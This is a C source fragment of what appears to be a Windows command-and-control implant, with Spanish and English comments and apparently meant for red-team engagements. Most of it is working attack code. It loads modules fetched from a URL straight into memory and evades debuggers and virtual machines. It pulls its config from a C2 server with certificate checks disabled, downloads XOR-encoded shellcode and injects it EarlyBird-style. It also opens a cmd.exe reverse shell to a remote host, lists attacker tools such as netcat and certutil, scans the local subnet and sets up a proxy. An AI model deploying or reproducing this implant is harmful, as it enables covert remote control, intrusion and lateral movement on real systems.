                    firstThunk->u1.Function = (ULONG_PTR)GetProcAddress(hDll, (LPCSTR)(origThunk->u1.Ordinal & 0xFFFF));
                } else {
                    IMAGE_IMPORT_BY_NAME* import = (IMAGE_IMPORT_BY_NAME*)((BYTE*)baseAddress + origThunk->u1.AddressOfData);
                    firstThunk->u1.Function = (ULONG_PTR)GetProcAddress(hDll, (LPCSTR)import->Name);
                }
                if (!firstThunk->u1.Function) {
                    printf("[-] ADVERTENCIA: No resuelto: %s!%p\n", dllName, (void*)origThunk->u1.AddressOfData);
                    fflush(stdout);
                }
            }
        }
    }

    return baseAddress;
}

// === Runs the module (DllMain or EntryPoint) ===
BOOL ExecuteModule(PVOID moduleBase) {
    IMAGE_DOS_HEADER* dosHeader = (IMAGE_DOS_HEADER*)moduleBase;
    IMAGE_NT_HEADERS* ntHeaders = (IMAGE_NT_HEADERS*)((BYTE*)moduleBase + dosHeader->e_lfanew);

    if (ntHeaders->OptionalHeader.AddressOfEntryPoint == 0) {
        return TRUE;
    }

    PVOID entryPoint = (BYTE*)moduleBase + ntHeaders->OptionalHeader.AddressOfEntryPoint;

    // Ejecutar TLS callbacks antes de cualquier cosa
    ExecuteTLSCallbacks(moduleBase);

    // === CASO 1: Tiene DllMain (DLL normal) ===
    if (ntHeaders->FileHeader.Characteristics & IMAGE_FILE_DLL) {
        typedef BOOL (WINAPI *DllMain_t)(HINSTANCE, DWORD, LPVOID);
        DllMain_t DllMain = (DllMain_t)entryPoint;

        // Primero: intentar DllMain
        if (DllMain((HINSTANCE)moduleBase, DLL_PROCESS_ATTACH, NULL)) {
            printf("[+] DllMain ejecutado exitosamente\n");
            fflush(stdout);
            return TRUE;
        } else {
            printf("[-] DllMain returned FALSE -> trying entry point...\n");
            fflush(stdout);
        }
    }

    // === CASE 2: If DllMain failed or it is not a DLL, run the entry point directly ===
    HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)entryPoint, NULL, 0, NULL);
    if (hThread) {
        printf("[+] EntryPoint ejecutado en hilo\n");
        fflush(stdout);
        WaitForSingleObject(hThread, INFINITE);
        CloseHandle(hThread);
        return TRUE;
    }

    printf("[-] Fallo al ejecutar EntryPoint\n");
    fflush(stdout);
    return FALSE;
}

// === Loads and runs a module from a URL ===
BOOL LoadModuleFromURL(const char* url) {
    printf("[*] Loading module from: %s\n", url);
    fflush(stdout);

    // === Normal module: load into local memory ===
    DWORD fileSize = 0;
    unsigned char* fileBuffer = DownloadToBuffer(url, &fileSize);
    if (!fileBuffer || fileSize == 0) {
        printf("[-] Failed to download module\n");
        return FALSE;
    }

    PVOID moduleBase = MapModuleToMemory(fileBuffer, fileSize);
    free(fileBuffer);

    if (!moduleBase) {
        printf("[-] Failed to map module into memory\n");
        return FALSE;
    }

    printf("[+] Module loaded at: 0x%p\n", moduleBase);

    if (!ExecuteModule(moduleBase)) {
        printf("[-] Fallo al ejecutar DllMain\n");
        VirtualFree(moduleBase, 0, MEM_RELEASE);
        return FALSE;
    }

    // === Optional activation for other modules ===
    HMODULE hDll = (HMODULE)moduleBase;

    typedef BOOL (WINAPI *startW_t)();
    startW_t pStartW = (startW_t)GetProcAddress(hDll, "startW");
    if (pStartW) {
        printf("[*] Ejecutando startW...\n");
        fflush(stdout);
        pStartW();
    }

    printf("[+] Normal module loaded and executed\n");
    return TRUE;
}

// === XOR ===
void xor_string(char* data, size_t len, char key) {
    for (int i = 0; i < len; i++) {
        data[i] ^= key;
    }
}

// === ANTI-ANALYSIS ===
BOOL anti_analysis() {
    if (IsDebuggerPresent()) {
        printf("[-] Debugger detectado.\n");
        fflush(stdout);
        return TRUE;
    }

#ifdef LZ_ALLOW_VM
    // Compile-time escape hatch for lab VM builds only: no env/registry
    // knob ships in engagement binaries.
    return FALSE;
#endif

    HKEY hKey;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "HARDWARE\\\\DESCRIPTION\\\\System", 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        char buffer[256];
        DWORD size = sizeof(buffer);
        if (RegQueryValueExA(hKey, "SystemBiosVersion", NULL, NULL, (LPBYTE)buffer, &size) == ERROR_SUCCESS) {
            if (strstr(buffer, "VMWARE") || strstr(buffer, "VBOX") || strstr(buffer, "XEN")) {
                printf("[-] Entorno virtualizado detectado.\n");
                fflush(stdout);
                RegCloseKey(hKey);
                return TRUE;
            }
        }
        RegCloseKey(hKey);
    }
    return FALSE;
}

BOOL load_lazyconf() {
    const char* url = "$URL/config.json";
    const char* method = "GET";
    const char* data = NULL;
    int max_retries = 3;

    printf("[*] load_lazyconf: intentando descargar config...\n");
    fflush(stdout);
    printf("[*] Enviando %s a: %s\n", method, url);
    fflush(stdout);

    for (int attempt = 0; attempt < max_retries; attempt++) {
        printf("[*] Intento %d/%d\n", attempt + 1, max_retries);
        fflush(stdout);

        HINTERNET hSession = WinHttpOpen(
            USER_AGENT,
            WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
            WINHTTP_NO_PROXY_NAME,
            WINHTTP_NO_PROXY_BYPASS,
            0
        );

        if (!hSession) {
            printf("[-] Error creating WinHTTP session\n");
            fflush(stdout);
            Sleep(1000);
            continue;
        }

        // Parse URL
        char host[256], path[512];
        int port = 443;
        const char* host_start = url;

        if (strstr(url, "https://")) {
            host_start = url + 8;
            port = 443;
        } else if (strstr(url, "http://")) {
            host_start = url + 7;
            port = 80;
        }

        const char* path_start = strchr(host_start, '/');
        const char* port_start = strchr(host_start, ':');

        if (port_start && (!path_start || port_start < path_start)) {
            int host_len = port_start - host_start;
            strncpy(host, host_start, host_len);
            host[host_len] = '\0';
            port = atoi(port_start + 1);
            if (path_start) {
                strcpy(path, path_start);
            } else {
                strcpy(path, "/");
            }
        } else if (path_start) {
            int host_len = path_start - host_start;
            strncpy(host, host_start, host_len);
            host[host_len] = '\0';
            strcpy(path, path_start);
        } else {
            strcpy(host, host_start);
            strcpy(path, "/");
        }

        printf("[D] Host: %s, Puerto: %d, Path: %s\n", host, port, path);
        fflush(stdout);

        HINTERNET hConnect = WinHttpConnect(hSession, UTF8ToWide(host), port, 0);
        if (!hConnect) {
            printf("[-] Error conectando a %s:%d\n", host, port);
            fflush(stdout);
            WinHttpCloseHandle(hSession);
            Sleep(1000);
            continue;
        }

        DWORD request_flags = 0;
        if (port == 443 || strstr(url, "https://")) {
            request_flags = WINHTTP_FLAG_SECURE;
        }

        HINTERNET hRequest = WinHttpOpenRequest(
            hConnect,
            UTF8ToWide(method),
            UTF8ToWide(path),
            NULL,
            WINHTTP_NO_REFERER,
            WINHTTP_DEFAULT_ACCEPT_TYPES,
            request_flags
        );

        if (!hRequest) {
            printf("[-] Error creando request\n");
            fflush(stdout);
            WinHttpCloseHandle(hConnect);
            WinHttpCloseHandle(hSession);
            Sleep(1000);
            continue;
        }

        // Configurar flags de seguridad para HTTPS
        if (request_flags & WINHTTP_FLAG_SECURE) {
            DWORD flags = SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                          SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                          SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                          SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;

            if (!WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags))) {
                printf("[-] Error configurando flags SSL (ignorando)\n");
                fflush(stdout);
            }
        }

        // Basic auth over the embedded C2 credentials
        char auth_header[512];
        char auth_plain[256];
        int auth_len = snprintf(auth_plain, sizeof(auth_plain), "%s:%s", C2_USER, C2_PASS);
        if (auth_len < 0 || auth_len >= (int)sizeof(auth_plain)) {
            WinHttpCloseHandle(hRequest);
            WinHttpCloseHandle(hConnect);
            WinHttpCloseHandle(hSession);
            Sleep(1000);
            continue;
        }
        char* auth_b64 = base64_encode((const unsigned char*)auth_plain, (size_t)auth_len);
        if (!auth_b64) {
            WinHttpCloseHandle(hRequest);
            WinHttpCloseHandle(hConnect);
            WinHttpCloseHandle(hSession);
            Sleep(1000);
            continue;
        }
        int hdr_len = snprintf(auth_header, sizeof(auth_header),
            "Authorization: Basic %s\r\n", auth_b64);
        if (hdr_len < 0 || hdr_len >= (int)sizeof(auth_header)) {
            free(auth_b64);
            WinHttpCloseHandle(hRequest);
            WinHttpCloseHandle(hConnect);
            WinHttpCloseHandle(hSession);
            Sleep(1000);
            continue;
        }
        free(auth_b64);
        if (!WinHttpAddRequestHeaders(hRequest, UTF8ToWide(auth_header), (DWORD)-1,
            WINHTTP_ADDREQ_FLAG_ADD)) {
            printf("[-] load_lazyconf: headers error\n");
            fflush(stdout);
        }
        BOOL sent = WinHttpSendRequest(
            hRequest,
            WINHTTP_NO_ADDITIONAL_HEADERS, 0,
            (void*)data, 0,
            0, 0
        );

        if (!sent) {
            DWORD error = GetLastError();
            printf("[-] WinHttpSendRequest failed, Code: %lu\n", error);
            WinHttpCloseHandle(hRequest);
            WinHttpCloseHandle(hConnect);
            WinHttpCloseHandle(hSession);
            Sleep(1000);
            continue;
        }

        if (!WinHttpReceiveResponse(hRequest, NULL)) {
            DWORD error = GetLastError();
            printf("[-] WinHttpReceiveResponse failed, Error: %lu\n", error);
            WinHttpCloseHandle(hRequest);
            WinHttpCloseHandle(hConnect);
            WinHttpCloseHandle(hSession);
            Sleep(1000);
            continue;
        }

        // Get HTTP status code
        DWORD statusCode = 0;
        DWORD size = sizeof(statusCode);
        WinHttpQueryHeaders(hRequest,
            WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
            NULL, &statusCode, &size, NULL);
        printf("[+] HTTP %lu\n", statusCode);
        fflush(stdout);

        // Leer respuesta
        char* response = NULL;
        DWORD totalSize = 0;
        DWORD bytesRead;
        char chunk[4096];

        while (WinHttpReadData(hRequest, chunk, sizeof(chunk), &bytesRead)) {
            if (bytesRead == 0) break;

            if (totalSize + bytesRead > MAX_RESPONSE_SIZE) {
                printf("[-] Response exceeds MAX_RESPONSE_SIZE\n");
                fflush(stdout);
                free(response);
                response = NULL;
                break;
            }
            char* newBuffer = realloc(response, totalSize + bytesRead + 1);
            if (!newBuffer) {
                printf("[-] realloc failed\n");
                fflush(stdout);
                if (response) free(response);
                response = NULL;
                break;
            }
            response = newBuffer;
            memcpy(response + totalSize, chunk, bytesRead);
            totalSize += bytesRead;
        }

        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);

        if (!response || totalSize == 0) {
            printf("[-] No response data in attempt %d\n", attempt + 1);
            fflush(stdout);
            Sleep(1000);
            continue;
        }

        response[totalSize] = '\0';
        printf("[+] Config descargada (%lu bytes): %.200s\n", totalSize, response);

        // PARSEAR JSON
        cJSON *root = cJSON_Parse(response);
        if (!root) {
            printf("[-] JSON parse error\n");
            free(response);
            fflush(stdout);
            Sleep(1000);
            continue;
        }

        // Extraer valores
        cJSON *port_item = cJSON_GetObjectItem(root, "reverse_shell_port");
        if (cJSON_IsNumber(port_item)) {
            lazyconf.reverse_shell_port = port_item->valueint;
        }

        cJSON *rhost_item = cJSON_GetObjectItem(root, "rhost");
        if (cJSON_IsString(rhost_item)) {
            strncpy(lazyconf.rhost, rhost_item->valuestring, sizeof(lazyconf.rhost) - 1);
            lazyconf.rhost[sizeof(lazyconf.rhost) - 1] = '\0';
        }

        cJSON *debug_item = cJSON_GetObjectItem(root, "enable_c2_implant_debug");
        if (cJSON_IsString(debug_item)) {
            strncpy(lazyconf.debug_implant, debug_item->valuestring, sizeof(lazyconf.debug_implant) - 1);
            lazyconf.debug_implant[sizeof(lazyconf.debug_implant) - 1] = '\0';
        }

        cJSON *ports_item = cJSON_GetObjectItem(root, "beacon_scan_ports");
        if (cJSON_IsArray(ports_item)) {
            int count = cJSON_GetArraySize(ports_item);
            lazyconf.num_ports = (count > 64) ? 64 : count;
            for (int i = 0; i < lazyconf.num_ports; ++i) {
                cJSON *port = cJSON_GetArrayItem(ports_item, i);
                if (cJSON_IsNumber(port)) {
                    lazyconf.ports[i] = port->valueint;
                }
            }
        }

        cJSON_Delete(root);
        free(response);
        return TRUE; // SUCCESS
    }

    printf("[-] Todos los intentos de carga de config fallaron\n");
    fflush(stdout);
    return FALSE;
}

HMODULE GetNtdllBase() {
    printf("[*] Buscando ntdll.dll...\n");
    fflush(stdout);

    PEB* peb;
#ifdef _WIN64
    __asm__ volatile ("movq %%gs:0x60, %0" : "=r" (peb));
#else
    __asm__ volatile ("movl %%fs:0x30, %0" : "=r" (peb));
#endif

    if (!peb || !peb->Ldr) return NULL;

    LIST_ENTRY* list = peb->Ldr->InMemoryOrderModuleList.Flink;
    LIST_ENTRY* head = list;

    do {
        LDR_DATA_TABLE_ENTRY* entry = (LDR_DATA_TABLE_ENTRY*)((BYTE*)list - 0x10);
        if (entry->BaseDllName.Length == 20 && entry->BaseDllName.Buffer) {
            if (entry->BaseDllName.Buffer[0] == L'n' &&
                entry->BaseDllName.Buffer[1] == L't' &&
                entry->BaseDllName.Buffer[2] == L'd' &&
                entry->BaseDllName.Buffer[3] == L'l' &&
                entry->BaseDllName.Buffer[4] == L'l' &&
                entry->BaseDllName.Buffer[5] == L'.' &&
                entry->BaseDllName.Buffer[6] == L'd' &&
                entry->BaseDllName.Buffer[7] == L'l' &&
                entry->BaseDllName.Buffer[8] == L'l') {
                printf("[+] ntdll.dll encontrado en: 0x%p\n", entry->DllBase);
                fflush(stdout);
                return (HMODULE)entry->DllBase;
            }
        }
        list = list->Flink;
    } while (list != head);

    HMODULE h = GetModuleHandleA("ntdll.dll");
    if (h) {
        printf("[+] ntdll.dll obtenido con fallback: 0x%p\n", h);
        fflush(stdout);
        return h;
    }

    printf("[-] No se pudo encontrar ntdll.dll\n");
    fflush(stdout);
    return NULL;
}

BOOL isVMByMAC() {
    printf("[*] Checking if running in a VM by MAC address...\n");
    fflush(stdout);

    PIP_ADAPTER_INFO adapterInfo = NULL;
    PIP_ADAPTER_INFO adapter = NULL;
    ULONG ulOutBufLen = 0;

    // Get required size
    if (GetAdaptersInfo(adapterInfo, &ulOutBufLen) == ERROR_BUFFER_OVERFLOW) {
        adapterInfo = (IP_ADAPTER_INFO*)malloc(ulOutBufLen);
        if (!adapterInfo) {
            printf("[-] Failed to allocate memory for adapter info.\n");
            fflush(stdout);
            return FALSE;
        }
    }

    // Get adapter information
    if (GetAdaptersInfo(adapterInfo, &ulOutBufLen) != NO_ERROR) {
        printf("[-] GetAdaptersInfo failed.\n");
        fflush(stdout);
        if (adapterInfo) free(adapterInfo);
        return FALSE;
    }

    // Prefijos de MAC de VMs conocidas
    const char* vmMACPrefixes[] = {
        "00:05:69",  // VMware
        "00:0C:29",  // VMware
        "00:50:56",  // VMware
        "08:00:27",  // VirtualBox
        "52:54:00"   // QEMU/KVM
    };
    int numPrefixes = 5;

    // Recorrer adaptadores
    adapter = adapterInfo;
    while (adapter) {
        // Saltar interfaces no activas o loopback
        if (adapter->Type != MIB_IF_TYPE_ETHERNET ||
            adapter->AddressLength != 6) {
            adapter = adapter->Next;
            continue;
        }

        // Formatear MAC como string: XX:XX:XX:XX:XX:XX
        char mac_str[18];
        snprintf(mac_str, sizeof(mac_str), "%02X:%02X:%02X",
                 adapter->Address[0],
                 adapter->Address[1],
                 adapter->Address[2]);

        // Comparar con prefijos de VM
        for (int i = 0; i < numPrefixes; i++) {
            if (strcmp(mac_str, vmMACPrefixes[i]) == 0) {
                printf("[+] VM detected: MAC prefix %s\n", mac_str);
                fflush(stdout);
                free(adapterInfo);
                return TRUE;
            }
        }

        adapter = adapter->Next;
    }

    if (adapterInfo) free(adapterInfo);
    return FALSE;
}

// === EXTRAER SHELLCODE ===
int extract_shellcode(const char* input, size_t len, unsigned char** out) {
    *out = NULL;
    unsigned char* sc = malloc(1024);
    size_t capacity = 1024;
    size_t count = 0;

    for (size_t i = 0; i < len - 3; i++) {
        if (input[i] == '\\\\' && input[i+1] == 'x' && i+3 < len) {
            char hex[3] = { input[i+2], input[i+3], '\\0' };
            char* end;
            long val = strtol(hex, &end, 16);
            if (end == hex + 2 && val >= 0 && val <= 255) {
                if (count >= capacity) {
                    capacity *= 2;
                    unsigned char* tmp = realloc(sc, capacity);
                    if (!tmp) { free(sc); return -1; }
                    sc = tmp;
                }
                sc[count++] = (unsigned char)(val ^ XOR_KEY);
                i += 3;
            }
        }
    }

    if (count == 0) { free(sc); return 0; }
    *out = sc;
    return count;
}


// Function to convert hex to bytes
BYTE hex_char_to_byte(char c) {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return 0;
}

void hex_to_bytes(const char* hex, BYTE* output, size_t len) {
    for (int i = 0; i < len; i++) {
        output[i] = (hex_char_to_byte(hex[i * 2]) << 4) | hex_char_to_byte(hex[i * 2 + 1]);
    }
}

// === executeLoader ===
void executeLoader(void *arg){
    // === 1. Validar y loguear inmediatamente ===
    if (!arg) {
        printf("[-] executeLoader: arg is NULL\n");
        fflush(stdout);
        return;
    }

    char* url = (char*)arg;
    printf("[*] executeLoader started for: %s\n", url);
    fflush(stdout);

    // === 2. Descargar ===
    DWORD fileSize = 0;
    unsigned char* raw_content = DownloadToBuffer(url, &fileSize);
    if (!raw_content || fileSize == 0) {
        printf("[-] executeLoader: Failed to download from %s\n", url);
        fflush(stdout);
        free(arg);
        return;
    }

    printf("[+] executeLoader: Downloaded %lu bytes\n", fileSize);
    fflush(stdout);

    // === 3. Extraer shellcode ===
    unsigned char* shellcode = NULL;
    int shellcode_len = extract_shellcode((char*)raw_content, fileSize, &shellcode);
    free(raw_content);

    if (!shellcode || shellcode_len <= 0) {
        printf("[-] executeLoader: Failed to extract shellcode\n");
        fflush(stdout);
        free(arg);
        return;
    }

    printf("[+] executeLoader: Shellcode extracted: %d bytes\n", shellcode_len);
    fflush(stdout);

    // === 4. Inyectar ===
    if (!EarlyBirdInject(shellcode, shellcode_len)) {
        printf("[-] executeLoader: EarlyBirdInject failed\n");
    } else {
        printf("[+] executeLoader: Shellcode injected successfully\n");
    }
    fflush(stdout);

    // === 5. Limpiar ===
    free(shellcode);
    free(arg);
}

// ========================
// SHELL INJECTION FUNCTION 
// ========================
void __cdecl ReverseShell(void* arg) {
    ReverseArgs* args = (ReverseArgs*)arg;
    if (!args) {
        printf("[D] ReverseShell: args is NULL\n");
        _endthread();
        return;
    }

    char ip[32];

    int port = args->port;
    strncpy(ip, args->host, 31);
    ip[31] = '\0';
    printf("[D] ReverseShell: Using IP=%s, PORT=%d\n", ip, port);
    free(args);  // Liberar inmediatamente

    // === Inicializar Winsock ===
    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2,2), &wsa) != 0) {
        printf("[D] ReverseShell: WSAStartup failed\n");
        _endthread();
        return;
    }
    printf("[D] ReverseShell: Winsock initialized\n");

    SOCKET s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (s == INVALID_SOCKET) {
        printf("[D] ReverseShell: socket() failed\n");
        WSACleanup();
        _endthread();
        return;
    }
    printf("[D] ReverseShell: Socket created\n");

    struct sockaddr_in sa = {0};
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = inet_addr(ip);
    sa.sin_port = htons((u_short)port);

    printf("[D] ReverseShell: Connecting to %s:%d...\n", ip, port);
    if (connect(s, (struct sockaddr*)&sa, sizeof(sa)) == SOCKET_ERROR) {
        printf("[D] ReverseShell: connect() failed, error=%d\n", WSAGetLastError());
        closesocket(s);
        WSACleanup();
        _endthread();
        return;
    }
    printf("[+] ReverseShell: Connected to %s:%d\n", ip, port);

    // === Pipes: entrada y salida del proceso ===
    SECURITY_ATTRIBUTES saAttr = { sizeof(SECURITY_ATTRIBUTES), NULL, TRUE };
    HANDLE hInRead = NULL, hInWrite = NULL;
    HANDLE hOutRead = NULL, hOutWrite = NULL;

    if (!CreatePipe(&hInRead, &hInWrite, &saAttr, 0)) {
        printf("[D] ReverseShell: CreatePipe (in) failed\n");
        goto cleanup;
    }
    if (!SetHandleInformation(hInWrite, HANDLE_FLAG_INHERIT, 0)) {
        printf("[D] ReverseShell: SetHandleInformation (in) failed\n");
        goto cleanup;
    }

    if (!CreatePipe(&hOutRead, &hOutWrite, &saAttr, 0)) {
        printf("[D] ReverseShell: CreatePipe (out) failed\n");
        goto cleanup;
    }
    if (!SetHandleInformation(hOutRead, HANDLE_FLAG_INHERIT, 0)) {
        printf("[D] ReverseShell: SetHandleInformation (out) failed\n");
        goto cleanup;
    }

    printf("[D] ReverseShell: Pipes created and handles set\n");

    // === Crear proceso: cmd.exe con stdin/stdout redirigidos ===
    STARTUPINFO si = { sizeof(si) };
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdInput = hInRead;
    si.hStdOutput = hOutWrite;
    si.hStdError = hOutWrite;

    PROCESS_INFORMATION pi = {0};


    BOOL success = CreateProcess(
        NULL,
        L"cmd.exe /k",  
        NULL, NULL, TRUE,
        CREATE_NO_WINDOW,
        NULL, NULL,
        &si, &pi
    );

    if (!success) {
        printf("[D] ReverseShell: CreateProcess failed, error=%lu\n", GetLastError());
        goto cleanup;
    }

    printf("[+] ReverseShell: cmd.exe started with /k, PID=%lu\n", pi.dwProcessId);

    // === Cerrar extremos que el padre no debe usar ===
    CloseHandle(hInRead);
    CloseHandle(hOutWrite);
    hInRead = NULL;
    hOutWrite = NULL;

    printf("[D] ReverseShell: Parent pipe ends closed\n");

    // === Hilo para leer salida del proceso (como en el ejemplo que funciona) ===
    DWORD WINAPI ReadFromProcess(LPVOID lpParam) {
        HANDLE hRead = (HANDLE)lpParam;
        char buffer[4096];
        DWORD n;

        while (1) {
            if (ReadFile(hRead, buffer, sizeof(buffer), &n, NULL)) {
                send(s, buffer, n, 0);  // Enviar al socket
            } else {
                break;  // Process closed output
            }
        }
        return 0;
    }

    // Lanzar hilo para leer salida del proceso
    HANDLE hReadThread = CreateThread(NULL, 0, ReadFromProcess, hOutRead, 0, NULL);
    if (hReadThread == NULL) {
        printf("[D] ReverseShell: Failed to create read thread\n");
        goto cleanup;
    }

    // === Bucle principal: leer del socket y escribir al proceso ===
    char buffer[4096];
    int r;
    DWORD n;

    while (1) {
        r = recv(s, buffer, sizeof(buffer), 0);
        if (r <= 0) break;

        // Add CRLF if missing
        if (r < sizeof(buffer) - 2) {
            if (buffer[r-1] != '\n') {
                buffer[r] = '\r';
                buffer[r+1] = '\n';
                r += 2;
            } else if (r == 1 || buffer[r-2] != '\r') {
                memmove(buffer + r, buffer + r - 1, 1);
                buffer[r-1] = '\r';
                r++;
            }
        }

        if (!WriteFile(hInWrite, buffer, r, &n, NULL)) {
            DWORD err = GetLastError();
            printf("[D] ReverseShell: WriteFile failed, error=%lu\n", err);
            break;
        }
    }

    printf("[*] ReverseShell: Connection closed, cleaning up...\n");

cleanup:
    printf("[D] ReverseShell: Entering cleanup\n");

    if (hInWrite) {
        FlushFileBuffers(hInWrite);
        CloseHandle(hInWrite);
    }
    if (hOutRead) {
        CloseHandle(hOutRead);
    }
    if (s != INVALID_SOCKET) {
        closesocket(s);
        WSACleanup();
    }
    if (pi.hProcess) CloseHandle(pi.hProcess);
    if (pi.hThread) CloseHandle(pi.hThread);

    printf("[*] ReverseShell: Thread ending gracefully\n");
    _endthread();
}

DWORD GetJitteredSleep(DWORD base_ms) {
    int jitter_percent = MIN_JITTER + rand() % (MAX_JITTER - MIN_JITTER + 1);
    return base_ms + (base_ms * jitter_percent / 100);
}

char* GetUsefulSoftware() {
    printf("[*] Searching for useful software...\n");
    fflush(stdout);

    const char* binaries[] = {
        "docker.exe", "nc.exe", "netcat.exe", "python.exe", "python3.exe",
        "php.exe", "perl.exe", "ruby.exe", "gcc.exe", "g++.exe",
        "ping.exe", "base64.exe", "socat.exe", "curl.exe", "wget.exe",
        "certutil.exe", "xterm.exe", "gpg.exe", "mysql.exe", "ssh.exe"
    };
    int numBinaries = 20;

    char* result = (char*)malloc(4096);
    if (!result) return NULL;
    result[0] = '\0';

    char path[1024];

    for (int i = 0; i < numBinaries; i++) {
        if (SearchPathA(NULL, binaries[i], NULL, sizeof(path), path, NULL)) {
            strcat(result, binaries[i]);
            strcat(result, ",");
        }
    }

    // If there are results, remove the trailing comma
    if (strlen(result) > 0) {
        result[strlen(result) - 1] = '\0';  // Remove trailing comma
    } else {
        strcpy(result, "none");
    }

    return result;  // Recuerda: el que llama debe hacer free()
}

char* base64_encode(const unsigned char* data, size_t inputLen) {
    char* out;
    size_t outLen = 4 * ((inputLen + 2) / 3);
    size_t i, j;
    int padding = 0;
    printf("[*] base64_encode...\n");
    fflush(stdout);
    out = (char*)malloc(outLen + 1);
    if (!out) return NULL;

    for (i = 0, j = 0; i < inputLen; i += 3) {
        uint32_t octet = 0;
        int bytes = 0;

        for (int k = 0; k < 3; k++) {
            if (i + k < inputLen) {
                octet |= data[i + k] << (16 - (k * 8));
                bytes++;
            }
        }

        if (bytes < 3) padding = 3 - bytes;

        for (int k = 0; k < 4; k++) {
            if (k < 4 - padding) {
                out[j++] = b64chars[(octet >> (6 * (3 - k))) & 0x3F];
            } else {
                out[j++] = '=';
            }
        }
    }

    out[j] = '\0';
    return out;
}

char* base64_decode(const char* input, size_t* out_len) {
    DWORD len = 0;
    if (!CryptStringToBinaryA(input, 0, CRYPT_STRING_BASE64, NULL, &len, NULL, NULL)) {
        printf("[-] base64_decode: CryptStringToBinaryA (1st) failed, Error: %lu\n", GetLastError());
        fflush(stdout);
        return NULL;
    }

    BYTE* buf = (BYTE*)malloc(len);
    if (!buf) {
        printf("[-] base64_decode: malloc failed\n");
        fflush(stdout);
        return NULL;
    }

    if (CryptStringToBinaryA(input, 0, CRYPT_STRING_BASE64, buf, &len, NULL, NULL)) {
        *out_len = len;
        printf("[D] base64_decode: Success, %zu bytes\n", *out_len);
        printf("[D] Decoded raw: ");
        for (size_t i = 0; i < min(*out_len, 32); i++) {
            printf("%02x ", buf[i]);
        }
        printf("\n");
        fflush(stdout);
        return (char*)buf;
    } else {
        printf("[-] base64_decode: CryptStringToBinaryA (2nd) failed, Error: %lu\n", GetLastError());
        fflush(stdout);
        free(buf);
        return NULL;
    }
}

typedef struct {
    char base[16];
    int start;
    int end;
    char live[1024];
} ArpScanArgs;

static int tcp_probe_alive(const char* ip) {
    static const int ports[] = {445, 135, 22, 5985};
    for (int p = 0; p < 4; p++) {
        SOCKET s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        if (s == INVALID_SOCKET) {
            continue;
        }
        u_long nonblocking = 1;
        ioctlsocket(s, FIONBIO, &nonblocking);
        struct sockaddr_in addr = {0};
        addr.sin_family = AF_INET;
        addr.sin_addr.s_addr = inet_addr(ip);
        addr.sin_port = htons((u_short)ports[p]);
        int alive = 0;
        if (connect(s, (struct sockaddr*)&addr, sizeof(addr)) == 0) {
            alive = 1;
        } else {
            fd_set writers;
            FD_ZERO(&writers);
            FD_SET(s, &writers);
            struct timeval timeout = {0, 150000};
            if (select(0, NULL, &writers, NULL, &timeout) > 0 && FD_ISSET(s, &writers)) {
                int error = 0;
                int error_len = sizeof(error);
                if (getsockopt(s, SOL_SOCKET, SO_ERROR, (char*)&error, &error_len) == 0 && error == 0) {
                    alive = 1;
                }
            }
        }
        closesocket(s);
        if (alive) {
            return 1;
        }
    }
    return 0;
}

void WINAPI arp_scan_thread(void* param) {
    ArpScanArgs* args = (ArpScanArgs*)param;
    for (int i = args->start; i <= args->end; i++) {
        char ip[16];
        snprintf(ip, sizeof(ip), "%s.%d", args->base, i);
        if (inet_addr(ip) == INADDR_NONE) {
            continue;
        }
        if (tcp_probe_alive(ip)) {
            if (strlen(args->live) > 0) {
                strcat(args->live, ",");
            }
            strcat(args->live, ip);
        }
    }
    _endthread();
}

void discoverLocalHosts() {
    char* myIP = GetIPs();
    if (!myIP) {
        printf("[!] Could not get local IP address.\n");
        fflush(stdout);
        return;
    }
    char* myIP_copy = _strdup(myIP);
    char* subnet = strtok(myIP_copy, ".");
    char* ip1 = strtok(NULL, ".");
    char* ip2 = strtok(NULL, ".");

    printf("[*] Discovering live hosts on local subnet...\n");
    fflush(stdout);

    char base[16];
    snprintf(base, sizeof(base), "%s.%s.%s", subnet, ip1, ip2);
    free(myIP_copy);

    if (discoveredLiveHosts) {
        free(discoveredLiveHosts);
        discoveredLiveHosts = NULL;
    }

    char liveHosts[4096] = {0};
    const int THREADS = 32;
    ArpScanArgs* args = (ArpScanArgs*)calloc(THREADS, sizeof(ArpScanArgs));
    if (args) {
        HANDLE handles[32];
        int per = (254 + THREADS - 1) / THREADS;
        int n = 0;
        for (int t = 0; t < THREADS; t++) {
            int s = 1 + t * per;
            int e = s + per - 1;
            if (e > 254) {
                e = 254;
            }
            if (s > e) {
                break;
            }
            strncpy(args[t].base, base, sizeof(args[t].base) - 1);
            args[t].start = s;
            args[t].end = e;
            handles[n] = (HANDLE)_beginthread(arp_scan_thread, 0, &args[t]);
            n++;
        }
        WaitForMultipleObjects(n, handles, TRUE, INFINITE);
        for (int t = 0; t < n; t++) {
            if (strlen(args[t].live) > 0) {
                if (strlen(liveHosts) > 0) {
                    strcat(liveHosts, ",");
                }
                strcat(liveHosts, args[t].live);
            }
        }
        free(args);
    }

    discoveredLiveHosts = _strdup(liveHosts);
    printf("[*] Discovered hosts: %s\n", discoveredLiveHosts ? discoveredLiveHosts : "None");
    fflush(stdout);
    free(myIP);
}

void WINAPI discover_worker(void* param) {
    discoverLocalHosts();
    InterlockedExchange(&discoveryRunning, 0);
    _endthread();
}

// startProxy.c

void initProxy() {
    if (!proxyInitialized) {
        InitializeCriticalSection(&proxyMutex);
        memset(proxySessions, 0, sizeof(proxySessions));
        memset(proxyListeners, 0, sizeof(proxyListeners));
